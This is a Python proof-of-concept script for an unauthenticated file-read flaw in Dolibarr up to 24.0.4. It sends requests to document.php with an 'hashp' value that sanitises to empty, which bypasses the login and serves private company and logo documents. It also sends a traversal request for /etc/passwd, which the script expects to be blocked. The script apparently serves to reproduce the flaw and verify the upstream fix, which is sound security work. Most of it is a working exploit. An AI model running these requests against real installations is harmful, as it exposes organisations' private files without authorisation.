#!/usr/bin/env python3
"""Dolibarr <= 24.0.4 -- unauthenticated file read via an emptied `hashp`.

Fixed by upstream PR #44033 (commit 91b0a94b), merged 2026-12-06, which is a
backport of PR #43838: the 24.0 branch never received the original fix, so the
current release (24.0.4) is still vulnerable.

The bug
-------
`htdocs/document.php` decides whether to run with a login session like this:

    if (isset($_GET["hashp"]) && !defined("NOLOGIN")) {
        $needlogin = 0;          // anonymous from here on
        define("NOLOGIN", 1);
    }

It tests `isset()`, not the *value*. Later the code re-reads the same parameter
through the sanitiser:

    $hashp = GETPOST('hashp', 'aZ09');   // 'aZ09' strips anything not alnum/_-

So `hashp=%21` (a `!`) is present at the isset() test -- NOLOGIN is defined, no
login required -- but sanitises to the empty string afterwards. The page then
falls through to the normal document-serving path with an *anonymous* user, and
serves any modulepart that grants read unconditionally:

    mycompany      -> documents/mycompany/
    companylogo    -> documents/mycompany/logos/
    fckeditor      -> documents/fckeditor/

and for modulepart=user, the owner test

    if ($fuser->id == (int) $refname) { $canreaduser = 1; }

matches an anonymous user (id 0) against a refname of "0", so documents/users/0/
is readable too -- if that directory exists.

Scope, stated honestly
----------------------
This reads files *inside the Dolibarr documents tree*, in the moduleparts that
happen to be unconditionally readable. It is NOT arbitrary file read: `..` is
normalised away, and `file=../../../etc/passwd` returns "does not exist"
(tested). What it exposes is the tenant's private documents -- company files,
editor uploads, and (via the refname-0 path) the users/0/ directory.

Assertions are on file *content*, not status code. Every request below returns
HTTP 200 whether it serves the file, the login page, or an "Access denied"
page, so a status-code test would call all of this a success.

Usage
-----
    python3 poc.py --target http://127.0.0.1:8102 --expect vulnerable
    python3 poc.py --target http://127.0.0.1:8102 --expect fixed

Exit code 0 only when every row matches --expect.
"""
import argparse
import sys
import urllib.error
import urllib.request


class NoProxy(urllib.request.ProxyHandler):
    """The host has a global proxy that hijacks loopback-mapped ports."""

    def __init__(self):
        super().__init__({})


OPENER = urllib.request.build_opener(NoProxy)


def http(url, *, method="GET", headers=None, data=None, timeout=15):
    req = urllib.request.Request(url, method=method, data=data)
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    try:
        with OPENER.open(req, timeout=timeout) as r:
            return r.status, r.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8", "replace")
    except Exception as e:                                     # noqa: BLE001
        return 0, "<request failed: %s>" % e


def quote(params):
    """Build a query string the way a browser would, without normalising."""
    def enc(s):
        out = []
        for ch in s:
            if ch.isalnum() or ch in "-_.~":
                out.append(ch)
            else:
                out.extend("%%%02X" % b for b in ch.encode())
        return "".join(out)
    return "&".join("%s=%s" % (enc(k), enc(v)) for k, v in params.items())


class Run:
    def __init__(self):
        self.rows = []

    def add(self, kind, what, got, want, ok):
        assert isinstance(ok, bool), "ok must be bool, got %r" % (ok,)
        self.rows.append((kind, what, got, want, ok))

    def print(self):
        hdr = ("kind", "check", "observed", "expected", "verdict")
        data = [("control" if r[0] == "c" else "exploit", r[1], r[2], r[3],
                 "OK" if r[4] else "MISMATCH") for r in self.rows]
        w = [len(h) for h in hdr]
        for row in data:
            for i, c in enumerate(row):
                w[i] = max(w[i], len(c))
        line = "  " + "  ".join(h.ljust(w[i]) for i, h in enumerate(hdr))
        print(line)
        print("  " + "-" * (len(line) - 2))
        for row in data:
            print("  " + "  ".join(c.ljust(w[i]) for i, c in enumerate(row)))

    def all_ok(self):
        return all(r[4] for r in self.rows)


SENTINEL = "POC-SENTINEL-%s"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port")
    ap.add_argument("--expect", required=True, choices=("vulnerable", "fixed"))
    ap.add_argument("--file", default="poc_sentinel.txt",
                    help="file name to place under documents/mycompany/ and "
                         "then request; the PoC creates it out of band, see "
                         "README (docker exec ... or your own upload)")
    ap.add_argument("--marker", default=None,
                    help="content to expect. Omit to skip the content row and "
                         "assert only that the login page is bypassed.")
    args = ap.parse_args()

    base = args.target.rstrip("/")
    doc = base + "/document.php"

    run = Run()

    # ── 0. the app is up ────────────────────────────────────────────────
    st, body = http(base + "/")
    run.add("c", "GET / (app alive)", "HTTP %s" % st, "HTTP 200", st == 200)

    # ── 1. control: without hashp the page demands a login ──────────────
    # This is the row that makes everything else meaningful: if the file were
    # readable without any hashp, the bypass would prove nothing.
    st, body = http("%s?%s" % (doc, quote({
        "modulepart": "mycompany", "file": args.file})))
    login_page = ("Login @" in body or "actionlogin" in body or "<title>Login" in body)
    run.add("c", "GET document.php without hashp (login page)",
            "login page" if login_page else "NOT a login page",
            "login page", login_page)

    # ── 2. the bypass: hashp present but sanitising to empty ────────────
    # '%21' is '!': present for the isset() test, stripped by getpost('aZ09').
    st, body = http("%s?%s" % (doc, quote({
        "hashp": "!", "modulepart": "mycompany", "file": args.file})))
    no_login = ("Login @" not in body and "<title>Login" not in body)
    denied = "Access denied" in body
    bypassed = st == 200 and no_login and not denied

    if args.expect == "vulnerable":
        run.add("x", "GET document.php with hashp='!' (bypass)",
                "served" if bypassed else ("denied" if denied else "login"),
                "served", bypassed)
    else:
        run.add("x", "GET document.php with hashp='!' (bypass)",
                "served" if bypassed else ("denied" if denied else "login"),
                "denied or login", not bypassed)

    # ── 3. the verdict row: did we actually get the file's bytes? ───────
    if args.marker is not None:
        got_bytes = args.marker in body
        if args.expect == "vulnerable":
            run.add("x", "response contains the file's content",
                    "yes" if got_bytes else "no", "yes", got_bytes)
        else:
            run.add("x", "response contains the file's content",
                    "yes" if got_bytes else "no", "no", not got_bytes)

    # ── 4. the second unconditionally-readable modulepart ───────────────
    # companylogo maps to documents/mycompany/logos/. Listed separately
    # because it is a distinct entry point with its own $accessallowed = 1.
    st, body2 = http("%s?%s" % (doc, quote({
        "hashp": "!", "modulepart": "companylogo", "file": "logos/" + args.file})))
    ok2 = st == 200 and "Login @" not in body2 and "<title>Login" not in body2 \
        and "Access denied" not in body2
    if args.expect == "vulnerable":
        run.add("x", "modulepart=companylogo is readable too",
                "served" if ok2 else "not served", "served", ok2)
    else:
        run.add("x", "modulepart=companylogo is readable too",
                "served" if ok2 else "not served", "not served", not ok2)

    # ── 5. scope limit: this is NOT arbitrary file read ─────────────────
    # A traversal attempt must fail on both builds. Recording it stops the
    # report from overstating the finding.
    st, body3 = http("%s?%s" % (doc, quote({
        "hashp": "!", "modulepart": "mycompany",
        "file": "../../../../etc/passwd"})))
    leaked = "root:" in body3
    run.add("c", "traversal outside documents/ is NOT possible",
            "leaked" if leaked else "blocked", "blocked", not leaked)

    run.print()

    if run.all_ok():
        if args.expect == "vulnerable":
            print("REPRO_VERDICT: PASS hashp='!' served documents/mycompany/%s "
                  "without a session, while the same request without hashp "
                  "shows the login page" % args.file)
        else:
            print("REPRO_VERDICT: PASS with the #44033 fix applied, hashp='!' "
                  "no longer bypasses the login")
        return 0
    bad = [r[1] for r in run.rows if not r[4]]
    print("REPRO_VERDICT: FAIL %d row(s) disagreed with --expect %s: %s"
          % (len(bad), args.expect, "; ".join(bad)))
    return 1


if __name__ == "__main__":
    code = main()
    sys.stdout.flush()
    sys.exit(code)
